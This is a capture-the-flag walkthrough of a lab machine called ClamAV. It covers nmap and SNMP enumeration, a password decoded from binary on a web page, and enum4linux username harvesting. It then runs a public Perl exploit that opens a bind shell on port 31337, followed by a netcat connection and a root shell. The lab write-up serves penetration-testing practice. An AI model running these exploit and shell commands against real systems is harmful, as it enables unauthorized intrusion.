# ClamAV

## Walkthrough

This machine is from PG Practise priotizes the recon phase of penetration testing the harder you enumerate the more information you will be getting to move ahead.

The Nmap scan reveals the following open ports.

![nmap](images/nmap.png)

Based on the TCP scan,  port 199 appears to be related to SNMP, so it is worth scanning for udp ports as well.

```bash
─$ sudo nmap -sU --top-ports 100 192.168.135.42              
[sudo] password for kali: 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-27 06:32 -0500
Nmap scan report for 192.168.135.42
Host is up (0.17s latency).
Not shown: 97 closed udp ports (port-unreach)
PORT    STATE         SERVICE
137/udp open          netbios-ns
138/udp open|filtered netbios-dgm
161/udp open          snmp

Nmap done: 1 IP address (1 host up) scanned in 106.28 seconds
```

I started enumerating the service running on port 80, which serve a simple static page with some binary numbers. I tried to decode it online to ascii which revealed the password **ifyoudontpwnmeuran00b**.

![binary-decode](images/binary.png)

Now we have a password but no username so i started to enumerate other ports in search of a valid username since gobuster did not find any interesting directories.

I started enumerating the SMB service using SMB shares which is inaccessible to anonymous user.

I quickly noted down the usernames from enum4linux on smb service and with the help of some Bash-fu, removed the unwanted information associated with them.


```bash
enu4linux -a 192.168.247.42
cat users.txt | grep SidTypeUser | cut -d '\' -f 2 | cut -d ' ' -f 1 > users
```
![enum4linux](images/enum.png)

I did not get any valid username with that password, so I moved forward with my enumeration of the other services.

![smb](images/smb.png)

Namp scripts show interesting processes running on port 161

```bash
nmap -sU -p 161 -sCV 192.168.135.42
```
![snmp](images/snmp.png)_

Searchsploit showed an exploit that matched our findings and could potentially lead to RCE. I copied the perl exploit which only needs target host and ran it.

![searchsploit](images/searchsploit.png)

Once the exploit runs, it opens a port on 31337 that we can connect to and get our foothold on the machine.

```bash
perl 4761.pl 192.168.247.42
```
Connect via netcat

```bash
nc 192.168.247.42 31337
/bin/bash -p
```

We now have root access to the machine and can easily grab the flag.

```bash
cat proof.txt;whoami; ifconfig 
```

![flag](images/flag.png)
